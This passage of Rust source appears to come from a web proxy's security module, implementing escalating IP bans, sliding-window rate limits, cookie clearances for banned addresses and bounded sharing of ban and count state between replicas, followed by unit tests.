/// `PARTS`: each in the part its ban is in, to be told after it.
pub fn cleared_in(part: usize) -> Vec<LetIn> {
    let rules: Vec<_> = registry()
        .bans
        .iter()
        .filter_map(|(key, bans)| Some((key.clone(), bans.upgrade()?)))
        .collect();
    let at = now();
    let mut all = Vec::new();
    for ((site, rule), bans) in rules {
        let cleared = bans.clearances();
        let here = (cleared.of.iter()).filter(|(client, cleared)| {
            cleared.lets_in(at) && Table::<Offender>::part(**client) == part
        });
        all.extend(here.map(|(client, cleared)| LetIn {
            site: site.clone(),
            rule: rule.clone(),
            client: *client,
            seconds_left: (cleared.until - at).div_ceil(1000),
        }));
    }
    all
}

/// For how many banned addresses of a rule it is kept that another replica
/// let somebody in: `learn_cleared`.
const MOST_LET_IN: usize = 1 << 16;

/// Takes up that another replica, or the proxy before this one, let a
/// cookie in for a banned address. It changes one thing here: connections
/// from that address are not closed before their handshake, where the
/// cookie is said. Whether a cookie is let in is still found out from the
/// cookie. Nothing for an address that is not banned here by that rule,
/// and for no longer than its ban here.
pub fn learn_cleared(site: &str, rule: &str, client: IpAddr) -> bool {
    let key = (site.to_string(), rule.to_string());
    let Some(bans) = registry().bans.get(&key).and_then(Weak::upgrade) else {
        return false;
    };
    let client = as_kept(client);
    let at = now();
    let until = (bans.clients.shard(client).clients.get(&client)).map(|o| o.until);
    let Some(until) = until.filter(|until| *until > at) else {
        return false;
    };
    let mut clearances = bans.clearances();
    if let Some(cleared) = (clearances.of.get_mut(&client)).filter(|c| c.until > at) {
        let news = !cleared.elsewhere;
        cleared.elsewhere = true;
        return news;
    }
    // What a replica says is kept within bounds, as everything else it
    // says: those of ended bans go first, and beyond the most that are
    // kept the door of one more address stays as it is.
    clearances.tidy(at);
    if clearances.of.len() >= MOST_LET_IN {
        // Full of what may have ended since: looked through whatever the
        // count was when that was last done, once a second at the most.
        if at >= clearances.tidied_at + 1000 {
            clearances.tidy_now(at);
        }
        if clearances.of.len() >= MOST_LET_IN {
            return false;
        }
    }
    let cleared = Cleared {
        until,
        elsewhere: true,
        ..Cleared::default()
    };
    if let Some(ended) = clearances.of.insert(client, cleared) {
        for (cookie, _) in &ended.cookies {
            clearances.owner.remove(cookie);
        }
    }
    true
}

/// A ban that has ended and is remembered, so that the client's next one
/// is longer.
pub struct Ended {
    pub site: String,
    pub rule: String,
    pub client: IpAddr,
    /// How many bans came before it in a row.
    pub earlier: u8,
    /// For how long it is remembered still.
    pub seconds_left: u64,
}

/// Every ban that has ended and is remembered.
#[cfg(test)]
pub fn ended() -> Vec<Ended> {
    (0..PARTS).flat_map(ended_in).collect()
}

/// The bans in one of the `PARTS` that have ended and are remembered, for
/// a replica that knows of none of them: see `bans_in`.
pub fn ended_in(part: usize) -> Vec<Ended> {
    let rules: Vec<_> = registry()
        .bans
        .iter()
        .filter_map(|(key, bans)| Some((key.clone(), bans.upgrade()?)))
        .collect();
    let at = now();
    let mut all = Vec::new();
    for ((site, rule), bans) in rules {
        // Only a rule that makes bans longer remembers any.
        if bans.longest.load(Relaxed) <= bans.duration.load(Relaxed) {
            continue;
        }
        let Some(shard) = bans.clients.shards.get(part) else {
            continue;
        };
        let shard = shard.lock().unwrap_or_else(|e| e.into_inner());
        let ended = shard
            .clients
            .iter()
            .filter(|(_, o)| o.until <= at && o.again > at);
        all.extend(ended.map(|(client, o)| Ended {
            site: site.clone(),
            rule: rule.clone(),
            client: *client,
            earlier: o.earlier,
            seconds_left: (o.again - at).div_ceil(1000),
        }));
    }
    all
}

/// Takes up what another replica remembers of a client's bans, the last of
/// which has ended: that `earlier` came before that one in a row, and that
/// the next is one more if it begins within `seconds`. This replica may
/// have started since, and would begin again with a short ban.
///
/// As with a ban that is reported, the other is believed as far as this
/// replica could have gone itself: it remembers for no longer than its
/// rule does, nothing under a rule that makes no ban longer, and nothing
/// of a client that the site's rules leave alone.
pub fn recall(site: &str, rule: &str, client: IpAddr, earlier: u8, seconds: u64) {
    let key = (site.to_string(), rule.to_string());
    let Some(bans) = registry().bans.get(&key).and_then(Weak::upgrade) else {
        return;
    };
    let (first, longest) = (bans.duration.load(Relaxed), bans.longest.load(Relaxed));
    if longest <= first {
        return;
    }
    let client = as_kept(client);
    let exempt = bans.exempt.lock().unwrap_or_else(|e| e.into_inner());
    if exempt.iter().any(|net| net.contains(client)) {
        return;
    }
    drop(exempt);
    let at = now();
    let again = at + seconds.saturating_mul(1000).min(longest);
    let (index, _) = position(at, bans.window);
    let mut shard = bans.clients.shard(client);
    let Shard {
        clients, no_room, ..
    } = &mut *shard;
    // It makes room as what another replica counted does: never among what
    // was counted here.
    let Some(offender) = entry(clients, no_room, client, at, index, true) else {
        return;
    };
    // A ban that is in force here says all of this already, and more.
    if offender.until > at {
        return;
    }
    // Of two that remember, the one that remembers more is right.
    if offender.again > at {
        offender.earlier = offender.earlier.max(earlier);
        offender.again = offender.again.max(again);
    } else {
        offender.earlier = earlier;
        offender.again = again;
    }
}

/// The bans in force and how often each site's rules applied, as JSON:
/// what the `security` command prints.
pub fn report() -> serde_json::Value {
    let bans: Vec<_> = bans()
        .into_iter()
        .map(|ban| {
            serde_json::json!({
                "site": ban.site,
                "rule": ban.rule,
                "client": ban.client.to_string(),
                "seconds_left": ban.seconds_left,
                "earlier_bans": ban.earlier,
            })
        })
        .collect();
    let events: Vec<_> = events()
        .into_iter()
        .map(|(site, rule, action, count)| {
            serde_json::json!({"site": site, "rule": rule, "action": action, "count": count})
        })
        .collect();
    serde_json::json!({"bans": bans, "events": events})
}

/// Lifts the bans of a client on every site, given as the client's address
/// or as the one it is listed under. Returns how many there were.
pub fn unban(client: IpAddr) -> usize {
    let (as_client, as_listed) = (subject(client), as_kept(client));
    let mut keys = vec![as_client];
    if as_listed != as_client {
        keys.push(as_listed);
    }
    let lift = |key: IpAddr| {
        let lifted = forget(key);
        if lifted > 0 {
            tell(News::Lifted { client: key });
        }
        lifted
    };
    keys.into_iter().map(lift).sum()
}

/// Lifts the bans of a client here, without telling anyone: for when the
/// word comes from another replica. `client` is the address it is counted
/// under (`subject`).
pub fn forget(client: IpAddr) -> usize {
    let client = as_kept(client);
    let rules: Vec<_> = registry().bans.values().filter_map(Weak::upgrade).collect();
    let at = now();
    rules
        .iter()
        .filter(|bans| {
            let mut shard = bans.clients.shard(client);
            let banned = shard.clients.get(&client).is_some_and(|o| o.until > at);
            if banned {
                shard.clients.remove(&client);
                // Whatever the client is counted for next is another count
                // than the one that went with this.
                ERA.fetch_add(1, Relaxed);
            }
            drop(shard);
            if banned && challenge::counted_for_a_cookie(client) {
                bans.clearances().banned(client, false);
            } else if banned {
                bans.clearances().lifted(client);
            }
            banned
        })
        .count()
}

/// What happened to a ban on this replica, for the others to know.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum News {
    Banned {
        site: String,
        rule: String,
        client: IpAddr,
        seconds: u64,
        /// The bans that came before this one in a row: see `Offender`.
        earlier: u8,
    },
    Lifted {
        client: IpAddr,
    },
    /// A browser at a banned address showed that it is not the one that
    /// was banned, for the first time since that ban began.
    Cleared {
        site: String,
        rule: String,
        client: IpAddr,
        seconds: u64,
    },
}

/// News that a replica which has fallen behind may miss before it is sent
/// everything again instead.
const NEWS_KEPT: usize = 1024;

static NEWS: OnceLock<tokio::sync::broadcast::Sender<News>> = OnceLock::new();

/// The bans that start or are lifted here from now on, for one listener.
/// The first call turns the telling on. A listener that falls more than
/// `NEWS_KEPT` behind is told so instead of the news it missed.
pub fn news() -> tokio::sync::broadcast::Receiver<News> {
    NEWS.get_or_init(|| tokio::sync::broadcast::channel(NEWS_KEPT).0)
        .subscribe()
}

fn tell(news: News) {
    // Without anyone listening there is nothing to do, and nothing done.
    if let Some(listeners) = NEWS.get() {
        let _ = listeners.send(news);
    }
}

/// Takes up a ban that another replica reports, for `seconds` from now,
/// which it says is one more after `earlier` others in a row. Returns
/// whether it is news: false for a rule this replica does not have, for a
/// client the site's rules leave alone, and for a ban it already has for
/// at least as long.
///
/// A replica is believed, but only as far as this one could have gone
/// itself: nobody is banned on another's word for longer than the rule
/// here bans for at the most.
pub fn learn(site: &str, rule: &str, client: IpAddr, seconds: u64, earlier: u8) -> bool {
    // A ban of no time is no ban. Taken for one, it would have the client's
    // failures start over, which is what the beginning of a ban does: a
    // replica that was taken over could keep a client from ever being
    // banned by saying so every few seconds.
    if seconds == 0 {
        return false;
    }
    let key = (site.to_string(), rule.to_string());
    let Some(bans) = registry().bans.get(&key).and_then(Weak::upgrade) else {
        return false;
    };
    let client = as_kept(client);
    let exempt = bans.exempt.lock().unwrap_or_else(|e| e.into_inner());
    if exempt.iter().any(|net| net.contains(client)) {
        return false;
    }
    drop(exempt);
    let at = now();
    let (first, longest) = (bans.duration.load(Relaxed), bans.longest.load(Relaxed));
    let until = at + seconds.saturating_mul(1000).min(longest);
    let (index, _) = position(at, bans.window);
    let mut shard = bans.clients.shard(client);
    let Shard {
        clients,
        untold,
        no_room,
    } = &mut *shard;
    let learned = match entry(clients, no_room, client, at, index, false) {
        // Every replica reports a ban that it knows of, each a moment
        // later than the last and in whole seconds: one that ends within
        // a couple of seconds of the one already here is that same ban.
        Some(offender) if offender.until + SAME_BAN < until => {
            // The failures that led to it are done with, here as on the
            // replica that reports it; the others are told so if they
            // heard of any from here.
            let counted = !offender.failures.only_heard();
            offender.start_over();
            // The replica that reports it may have started since the bans
            // before this one, which this replica knows of then: the next
            // ban is as long as the one who remembers most would make it.
            // A ban that is in force here already is this same one, as two
            // replicas saw it.
            let known = match (offender.until > at, at < offender.again) {
                (true, _) => offender.earlier,
                (false, true) => offender.earlier.saturating_add(1),
                (false, false) => 0,
            };
            offender.earlier = earlier.max(known);
            offender.until = until;
            offender.again = again(until, first, longest);
            if counted {
                bans.clients
                    .changed(&mut offender.failures, client, untold, false);
            }
            true
        }
        _ => false,
    };
    drop(shard);
    if learned && challenge::counted_for_a_cookie(client) {
        bans.clearances().banned(client, true);
    }
    learned
}

/// How much later, in milliseconds, a reported ban has to end than the one
/// already in force for it to be taken as another.
const SAME_BAN: u64 = 2000;

/// What a replica says it has counted for one client so far: all of it, not
/// what is new since it last spoke. Said twice, or late, it adds nothing
/// twice.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Count {
    pub client: IpAddr,
    /// The window that `current` was counted in; `previous` is from the one
    /// before it.
    pub index: u64,
    pub current: u32,
    pub previous: u32,
    /// Which count this is, of those that started over on that replica.
    /// Failures towards a ban start over; requests let through do not.
    pub era: u32,
}

/// The counts of one rule: those that this replica tells the others, or
/// those that it hears from one of them.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Counted {
    pub site: String,
    pub rule: String,
    /// Whether these are failures towards a ban, and not requests let
    /// through under a rate limit.
    pub failures: bool,
    pub counts: Vec<Count>,
    /// With failures, the paths that each of the clients probed, as the
    /// marks they are remembered by: one list for each client.
    pub probed: Vec<[u32; PROBES]>,
}

/// What a table keeps per client, as the other replicas are told of it.
trait Told {
    fn counted(&mut self) -> &mut Window;

    /// Adds what this replica says of the client, as of window `index`: in
    /// any case, or only if something was counted here.
    fn say(&self, client: IpAddr, index: u64, in_any_case: bool, to: &mut Counted);
}

impl Told for Window {
    fn counted(&mut self) -> &mut Window {
        self
    }

    fn say(&self, client: IpAddr, index: u64, in_any_case: bool, to: &mut Counted) {
        let (index, current, previous) = self.here(index);
        if in_any_case || current > 0 || previous > 0 {
            to.counts.push(Count {
                client,
                index,
                current,
                previous,
                era: 0,
            });
        }
    }
}

impl Told for Offender {
    fn counted(&mut self) -> &mut Window {
        &mut self.failures
    }

    fn say(&self, client: IpAddr, index: u64, in_any_case: bool, to: &mut Counted) {
        let (index, current, previous) = self.failures.here(index);
        if in_any_case || current > 0 || previous > 0 {
            to.counts.push(Count {
                client,
                index,
                current,
                previous,
                era: self.era,
            });
            to.probed.push(self.probed);
        }
    }
}

impl<V: Told> Table<V> {
    /// Adds to `to` what the other replicas are still to be told, or with
    /// `all` everything that was counted here and still matters.
    fn say(&self, all: bool, index: u64, to: &mut Counted) {
        for shard in &self.shards {
            let mut shard = shard.lock().unwrap_or_else(|e| e.into_inner());
            let Shard {
                clients, untold, ..
            } = &mut *shard;
            if all {
                for (client, kept) in clients.iter() {
                    kept.say(*client, index, false, to);
                }
                continue;
            }
            let waiting = untold.len();
            for client in untold.drain(..) {
                let Some(kept) = clients.get_mut(&client) else {
                    continue;
                };
                let window = kept.counted();
                // A count that started over is news too, though it says
                // nothing was counted.
                if std::mem::take(&mut window.untold) {
                    window.told = window.current;
                    kept.say(client, index, true, to);
                }
            }
            // A list that many addresses once made long is not kept long.
            if untold.capacity() > 256 && untold.capacity() / 8 > waiting {
                untold.shrink_to(2 * waiting);
            }
        }
    }
}

/// Has what is counted here noted from now on, for other replicas to be
/// told. Without it nothing is noted, and there is nothing to tell.
pub fn share() {
    SHARED.store(true, Relaxed);
}

/// Returns once something was counted here that the other replicas have not
/// been told.
pub async fn counted() {
    COUNTED.notified().await;
}

/// Returns once some of that is close to a limit, and should be told at
/// once: see `Window::pressing`.
pub async fn pressing() {
    HURRY.notified().await;
}

/// What was counted here and the other replicas have not been told, since
/// this was last asked.
pub fn untold() -> Vec<Counted> {
    // Before the looking, so that whatever is counted from here on asks for
    // another look: see `Table::changed`.
    WAITING.store(false, SeqCst);
    PRESSING.store(false, SeqCst);
    say(false)
}

/// Everything that was counted here and still matters, for a replica that
/// knows none of it.
pub fn counts() -> Vec<Counted> {
    say(true)
}

/// Everything that was counted here and still matters, whether or not
/// there are replicas that it is told to: for the proxy that takes over
/// from this one.
pub fn all_counted() -> Vec<Counted> {
    said(true)
}

fn say(all: bool) -> Vec<Counted> {
    if !SHARED.load(Relaxed) {
        return Vec::new();
    }
    said(all)
}

fn said(all: bool) -> Vec<Counted> {
    let wanted = |untold: &AtomicBool| all || (untold.load(SeqCst) && untold.swap(false, SeqCst));
    let (limits, bans): (Vec<_>, Vec<_>) = {
        let registry = registry();
        let limits = registry.counters.iter().filter_map(|(key, counter)| {
            let counter = counter.upgrade()?;
            wanted(&counter.clients.untold).then(|| (key.clone(), counter))
        });
        let bans = registry.bans.iter().filter_map(|(key, bans)| {
            let bans = bans.upgrade()?;
            wanted(&bans.clients.untold).then(|| (key.clone(), bans))
        });
        (limits.collect(), bans.collect())
    };
    let at = now();
    let mut said = Vec::new();
    for ((site, rule), counter) in limits {
        let mut counted = Counted {
            site,
            rule,
            ..Counted::default()
        };
        let (index, _) = position(at, counter.window);
        counter.clients.say(all, index, &mut counted);
        said.push(counted);
    }
    for ((site, rule), bans) in bans {
        let mut counted = Counted {
            site,
            rule,
            failures: true,
            ..Counted::default()
        };
        let (index, _) = position(at, bans.window);
        bans.clients.say(all, index, &mut counted);
        said.push(counted);
    }
    said.retain(|counted| !counted.counts.is_empty());
    said
}

/// What a replica last said of one client.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct Said {
    index: u64,
    era: u32,
    current: u32,
    previous: u32,
}

impl Said {
    /// Takes in what the replica says now, and returns how much more that
    /// is than what it said before: in its present window, and in the one
    /// before it.
    ///
    /// What it says only ever moves on: to a later window, to a count that
    /// started over later, or to a higher number. Anything else was said
    /// before what is known already, and changes nothing.
    fn more(&mut self, says: &Count) -> (u32, u32) {
        match (says.index, says.era).cmp(&(self.index, self.era)) {
            std::cmp::Ordering::Less => (0, 0),
            std::cmp::Ordering::Equal => {
                let more = (
                    says.current.saturating_sub(self.current),
                    says.previous.saturating_sub(self.previous),
                );
                self.current = self.current.max(says.current);
                self.previous = self.previous.max(says.previous);
                more
            }
            std::cmp::Ordering::Greater => {
                // On to its next window with the same count: what it said
                // of the last one is known, and may not have been all.
                let next = says.index == self.index.wrapping_add(1) && says.era == self.era;
                let known = if next { self.current } else { 0 };
                *self = Said {
                    index: says.index,
                    era: says.era,
                    current: says.current,
                    previous: says.previous,
                };
                (says.current, says.previous.saturating_sub(known))
            }
        }
    }
}

/// What one other replica has said that it counted, rule by rule and client
/// by client.
///
/// A replica says how much it has counted so far, and what is new in that
/// is the difference to what it said before, which is what this is kept
/// for. That makes what replicas tell each other safe to say twice, to
/// lose, and to say again after a connection was lost: the latest word is
/// all that counts. The sum that a request is held against is kept with
/// the client's own count, so that no request has to add anything up.
///
/// What another replica says can only add to what this one counted
/// itself. It can make this replica refuse a client sooner; it cannot make
/// it forget what it saw.
#[derive(Default)]
pub struct Heard {
    rules: HashMap<(bool, String, String), HeardOf>,
}

/// What a replica said about one rule.
struct HeardOf {
    clients: HashMap<IpAddr, Said>,
    /// The latest window it spoke of, and what that was when the clients
    /// it has not spoken of since were last cleared out.
    newest: u64,
    cleared: u64,
    /// When it last spoke of the rule, and how long a window of the rule
    /// is.
    at: Instant,
    span: Duration,
}

impl HeardOf {
    /// How much the replica must have counted for a client that it has not
    /// spoken of, for what it says to be taken in. Anything will do while
    /// the list of its clients is less than half full. From there on it
    /// takes twice as much for every half of the room that is gone: many
    /// addresses that each ask once fill half of the list and no more, and
    /// the last of the room is for those who come close to a limit.
    fn needed(&self) -> u64 {
        match MAX_HEARD.checked_sub(self.clients.len()) {
            Some(room) if room > 0 => (MAX_HEARD as u64 / 2).div_ceil(room as u64),
            _ => u64::MAX,
        }
    }

    /// Forgets what the replica said two windows ago and before, if it has
    /// moved on a window since that was last done: it is of no use any
    /// more.
    fn forget_old(&mut self) {
        if self.newest > self.cleared {
            let newest = self.newest;
            self.clients
                .retain(|_, said| said.index.saturating_add(1) >= newest);
            self.cleared = newest;
            // And the room that many addresses once took is given back.
            if self.clients.capacity() > 4 * self.clients.len().max(64) {
                self.clients.shrink_to(2 * self.clients.len());
            }
        }
    }
}

/// How long after the two windows that a replica's word can matter for it
/// is kept, when the replica says nothing more about a rule.
const KEPT: Duration = Duration::from_secs(10);
/// Of how many clients it is kept what a replica said about one rule: no
/// more than a table here holds, and as many as fit into the memory that
/// a list half as long would take as well, which is some six megabytes.
/// See `HeardOf::needed` for who gets on the list as it fills up.
const MAX_HEARD: usize = SHARDS * MAX_CLIENTS / 8 * 7;

impl Heard {
    /// Takes in what the replica says it has counted under a rule, and adds
    /// what is new in it to what this replica knows the others counted.
    pub fn take(&mut self, said: &Counted) {
        enum Kept {
            Requests(Arc<Counter>),
            Failures(Arc<Bans>),
        }
        let key = (said.site.clone(), said.rule.clone());
        let kept = {
            let registry = registry();
            match said.failures {
                false => {
                    let counter = registry.counters.get(&key).and_then(Weak::upgrade);
                    counter.map(Kept::Requests)
                }
                true => {
                    let bans = registry.bans.get(&key).and_then(Weak::upgrade);
                    bans.map(Kept::Failures)
                }
            }
        };
        // A rule that this replica does not have.
        let Some(kept) = kept else { return };
        let span = match &kept {
            Kept::Requests(counter) => counter.window,
            Kept::Failures(bans) => bans.window,
        };
        let of = self
            .rules
            .entry((said.failures, key.0, key.1))
            .or_insert_with(|| HeardOf {
                clients: HashMap::new(),
                newest: 0,
                cleared: 0,
                at: Instant::now(),
                span: Duration::ZERO,
            });
        (of.at, of.span) = (Instant::now(), Duration::from_millis(span));
        let at = now();
        const NOTHING: [u32; PROBES] = [0; PROBES];
        for (n, count) in said.counts.iter().enumerate() {
            let client = as_kept(count.client);
            of.newest = of.newest.max(count.index);
            let so_far = u64::from(count.current) + u64::from(count.previous);
            if so_far < of.needed() && !of.clients.contains_key(&client) {
                // What it said two windows ago is in the way of nothing.
                of.forget_old();
                // What is said of a client that the list has no room for
                // is not taken in at all, since it could not be told from
                // what is said of it next. Each replica still holds the
                // client to what it sees itself, and once more was counted
                // for it, all of that is news.
                if so_far < of.needed() {
                    continue;
                }
            }
            let known = of.clients.get(&client).copied();
            let (now, before) = of.clients.entry(client).or_default().more(count);
            let taken = match &kept {
                Kept::Requests(counter) => counter.heard(client, now, before, at),
                Kept::Failures(bans) => {
                    let probed = said.probed.get(n).unwrap_or(&NOTHING);
                    bans.heard(client, now, before, probed, at)
                }
            };
            // No room for it: then it is as if it had not been said, and
            // the next time the replica says how much it has counted, all
            // of this is new again.
            if !taken {
                match known {
                    Some(known) => of.clients.insert(client, known),
                    None => of.clients.remove(&client),
                };
            }
        }
        of.forget_old();
    }

    /// Forgets what the replica said about rules that it has not spoken of
    /// for longer than its word on them can matter. Returns whether there
    /// is nothing left.
    pub fn tidy(&mut self) -> bool {
        self.rules
            .retain(|_, of| of.at.elapsed() < 2 * of.span + KEPT);
        self.rules.is_empty()
    }
}

/// How often rules applied, as (site, rule, action, count), for the
/// metrics.
pub fn events() -> Vec<(String, &'static str, &'static str, u64)> {
    let registry = registry();
    let mut all = Vec::new();
    for (site, events) in &registry.events {
        for (rule, counts) in [("rate_limit", &events.limited), ("ban", &events.banned)] {
            for (action, count) in ["refused", "counted"].iter().zip(counts) {
                all.push((site.clone(), rule, *action, count.load(Relaxed)));
            }
        }
        // Every finding with four outcomes each would be mostly zeros.
        for (finding, counts) in Finding::ALL.iter().zip(&events.found) {
            for (outcome, count) in OUTCOMES.iter().zip(counts) {
                match count.load(Relaxed) {
                    0 => {}
                    n => all.push((site.clone(), finding.name(), *outcome, n)),
                }
            }
        }
    }
    all
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::Config;

    fn request(method: &str, path: &str) -> Parts {
        let request = http::Request::builder().method(method).uri(path);
        request.body(()).unwrap().into_parts().0
    }

    fn security(name: &str, directives: &str) -> Security {
        let config = Config::parse(&format!(":80 {{\n{directives}\n file_server\n}}\n")).unwrap();
        Security::new(name, &config.sites[0])
    }

    fn ip(text: &str) -> IpAddr {
        text.parse().unwrap()
    }

    /// Who is closed before the handshake: those the site refuses for a
    /// ban, where no cookie is let in from the address, here or at another
    /// replica.
    #[test]
    fn who_is_kept_out_at_the_door() {
        let rule = "ban for 1m after 2 failures";
        let s = security("door.test", rule);
        let (client, other) = (ip("198.51.100.90"), ip("198.51.100.91"));
        let ban = |s: &Security, client| {
            s.failed(client);
            s.failed(client);
        };
        assert!(!s.keeps_out(client));
        ban(&s, client);
        assert!(s.keeps_out(client) && kept_out_anywhere(client, Shut::ToTheBanned));
        assert!(!s.keeps_out(other) && !kept_out_anywhere(other, Shut::ToTheBanned));

        // Another replica let a cookie in from the address: that is said
        // once, and for an address and a rule that ban here only.
        let told = || {
            let all = (0..PARTS).flat_map(cleared_in);
            let ours: Vec<_> = all.filter(|c| c.site == "door.test").collect();
            ours.iter()
                .map(|c| (c.rule.clone(), c.client, c.seconds_left))
                .collect::<Vec<_>>()
        };
        assert!(told().is_empty());
        assert!(!learn_cleared("door.test", rule, other));
        assert!(!learn_cleared(
            "door.test",
            "ban for 2m after 2 failures",
            client
        ));
        assert!(!learn_cleared("elsewhere.test", rule, client));
        assert!(s.keeps_out(client));
        assert!(learn_cleared("door.test", rule, client));
        assert!(!learn_cleared("door.test", rule, client));
        assert!(!s.keeps_out(client) && !kept_out_anywhere(client, Shut::ToTheBanned));
        // It is passed on in turn, to a replica that starts later.
        let passed = told();
        assert_eq!(passed.len(), 1, "{passed:?}");
        assert_eq!((passed[0].0.as_str(), passed[0].1), (rule, client));
        assert!((55..=60).contains(&passed[0].2), "{passed:?}");
        // No cookie is let in for it: each still shows itself.
        assert!(s.banned(client).is_some());
        // A door that is shut to all keeps it out all the same.
        assert!(s.shuts_out(client, Shut::ToAll) && kept_out_anywhere(client, Shut::ToAll));
        // With the ban lifted, what the other said goes with it: it was
        // for that ban, and is not kept for the next.
        assert_eq!(forget(client), 1);
        assert!(told().is_empty());
        ban(&s, client);
        assert!(s.keeps_out(client));

        // What replicas say of it is kept within bounds: for no more
        // addresses than `MOST_LET_IN`, those of ended bans not among them.
        let many = security("door-many.test", rule);
        let bans = &many.ban.as_ref().unwrap().bans;
        let stale = Cleared {
            until: now() - 1,
            elsewhere: true,
            ..Cleared::default()
        };
        let live = || Cleared {
            until: now() + 60_000,
            elsewhere: true,
            ..Cleared::default()
        };
        let address = |n: u32| IpAddr::V4((0x0b00_0000 + n).into());
        (bans.clearances().of).insert(address(0), stale);
        for n in 1..MOST_LET_IN as u32 {
            bans.clearances().of.insert(address(n), live());
        }
        ban(&many, client);
        assert!(learn_cleared("door-many.test", rule, client));
        assert!(!bans.clearances().of.contains_key(&address(0)));
        let fourth = ip("198.51.100.93");
        ban(&many, fourth);
        assert!(!learn_cleared("door-many.test", rule, fourth));
        assert!(many.keeps_out(fourth));
        assert_eq!(bans.clearances().of.len(), MOST_LET_IN);
        // Full of bans that have ended since, it makes room: also where so
        // many were kept when it last looked that it would not look again
        // by itself.
        assert!(bans.clearances().tidied > MOST_LET_IN / 2);
        for cleared in bans.clearances().of.values_mut() {
            cleared.until = now() - 1;
        }
        bans.clearances().tidied_at = now() - 1000;
        assert!(learn_cleared("door-many.test", rule, fourth));
        assert!(!many.keeps_out(fourth));
        assert_eq!(bans.clearances().of.len(), 1);
        // Later tests look at who is kept out anywhere.
        assert_eq!(forget(fourth), 1);
        assert!(bans.clearances().of.is_empty());

        // A rule that only counts closes nothing.
        let counting = security("door-count.test", "ban for 1m after 2 failures count");
        let third = ip("198.51.100.92");
        ban(&counting, third);
        assert!(!counting.keeps_out(third));
        assert!(!kept_out_anywhere(third, Shut::ToTheBanned));
        assert!(!kept_out_anywhere(third, Shut::ToAll));
        // Whom the site leaves alone since is not kept out by a ban from
        // before, whether the site is known or not.
        let before = security("door-exempt.test", rule);
        ban(&before, other);
        assert!(before.keeps_out(other) && kept_out_anywhere(other, Shut::ToTheBanned));
        let since = security(
            "door-exempt.test",
            &format!("{rule}\n exempt 198.51.100.91"),
        );
        assert!(!since.keeps_out(other) && !kept_out_anywhere(other, Shut::ToTheBanned));
    }

    #[test]
    fn a_banned_cookie_stays_out() {
        let s = security(
            "cookies.test",
            "ban for 1m doubling up to 1h after 2 failures",
        );
        let client = ip("198.51.100.80");
        s.failed(client);
        s.failed(client);
        let until = s.challenged(client).unwrap();
        let cookie = |n: u32| crate::challenge::tests::work(client, until, &format!("{n:032x}"));
        let first = cookie(0);
        assert!(s.keeps_out(client));
        let counted_as = s.cleared(client, &first).unwrap();
        assert_eq!(s.cleared(client, &first), Some(counted_as));
        assert!(!s.keeps_out(client));
        // Its refusals ban it, for as long as a ban of the address can be,
        // which is longer than the cookie lasts.
        s.failed(counted_as);
        s.failed(counted_as);
        assert!(s.cleared(client, &first).is_none());
        let bans = &s.ban.as_ref().unwrap().bans;
        let ends = bans.clients.shard(counted_as).clients[&counted_as].until;
        assert!(ends >= now() + 3_590_000, "{}", ends - now());
        // It stays out once a full table lets go of its ban.
        bans.clients.shard(counted_as).clients.remove(&counted_as);
        assert!(s.cleared(client, &first).is_none());
        // So does one banned at another replica, as soon as it is heard of.
        let second = cookie(1);
        let other = s.cleared(client, &second).unwrap();
        assert!(learn(
            "cookies.test",
            "ban for 1m doubling up to 1h after 2 failures",
            other,
            3600,
            0
        ));
        bans.clients.shard(other).clients.remove(&other);
        assert!(s.cleared(client, &second).is_none());
        // Eight per address and ban, those banned among them.
        let given = (2..20)
            .filter(|n| s.cleared(client, &cookie(*n)).is_some())
            .count();
        assert_eq!(given, 6);
        // The cookie of another address is nothing here.
        assert!(s.cleared(ip("198.51.100.81"), &cookie(3)).is_none());
        // A cookie whose ban is lifted by hand is let in again.
        let third = cookie(2);
        let third_as = s.cleared(client, &third).unwrap();
        s.failed(third_as);
        s.failed(third_as);
        assert!(s.cleared(client, &third).is_none());
        assert_eq!(unban(third_as), 1);
        assert_eq!(s.cleared(client, &third), Some(third_as));
        // What the cookies of an ended ban were for goes with them.
        assert_eq!(bans.clearances().owner.len(), 8);
        bans.clearances().of.get_mut(&client).unwrap().until = 1;
        let other = ip("198.51.100.82");
        s.failed(other);
        s.failed(other);
        let until = s.challenged(other).unwrap();
        let work = crate::challenge::tests::work(other, until, &format!("{:032x}", 1));
        assert!(s.cleared(other, &work).is_some());
        forget(client);
        s.failed(client);
        s.failed(client);
        let until = s.challenged(client).unwrap();
        let work = crate::challenge::tests::work(client, until, &format!("{:032x}", 99));
        assert!(s.cleared(client, &work).is_some());
        assert_eq!(bans.clearances().owner.len(), 2);
    }

    #[test]
    fn a_full_table_lets_go_of_a_cookies_ban_last_and_never_of_an_address() {
        let banned = Offender {
            until: 10_000,
            ..Offender::default()
        };
        let cookie = ip("ff00:1:2:3::");
        assert_eq!(banned.worth(cookie, 5_000, 0, false), Some(u32::MAX));
        assert_eq!(banned.worth(ip("2001:db8::"), 5_000, 0, false), None);
        assert_eq!(banned.worth(ip("198.51.100.1"), 5_000, 0, false), None);
    }

    #[test]
    fn windows_slide() {
        let mut w = Window::default();
        w.roll(5);
        w.current = 10;
        assert_eq!(w.recent(0.5), 10.0);
        // Half into the next window, half of the previous one still counts.
        w.roll(6);
        w.current = 2;
        assert_eq!(w.recent(0.5), 7.0);
        assert_eq!(w.recent(0.9), 3.0);
        // After a window with nothing in it, the past is forgotten.
        w.roll(8);
        assert_eq!(w.recent(0.0), 0.0);
        assert!(w.forgettable(10) && !w.forgettable(9));
        assert_eq!(position(2500, 1000), (2, 0.5));
    }

    #[test]
    fn counters_stop_at_the_limit() {
        let counter = Counter {
            window: 60_000,
            clients: Table::new(),
        };
        let (a, b) = (ip("203.0.113.1"), ip("203.0.113.2"));
        let at = 600_000;
        for _ in 0..3 {
            assert!(counter.admit(a, at, 3));
        }
        // Refused requests are not counted, so the number stays put.
        assert!(!counter.admit(a, at, 3) && !counter.admit(a, at + 100, 3));
        assert_eq!(counter.recent(a, at + 100), 3.0);
        // Another client has its own count.
        assert!(counter.admit(b, at, 3));
        // 40 s into the next window, 2 of 3 have aged out.
        assert!(counter.admit(a, at + 100_000, 3) && counter.admit(a, at + 100_000, 3));
        assert!(!counter.admit(a, at + 100_000, 3));
        // And much later everything has.
        assert_eq!(counter.recent(a, at + 300_000), 0.0);
    }

    #[test]
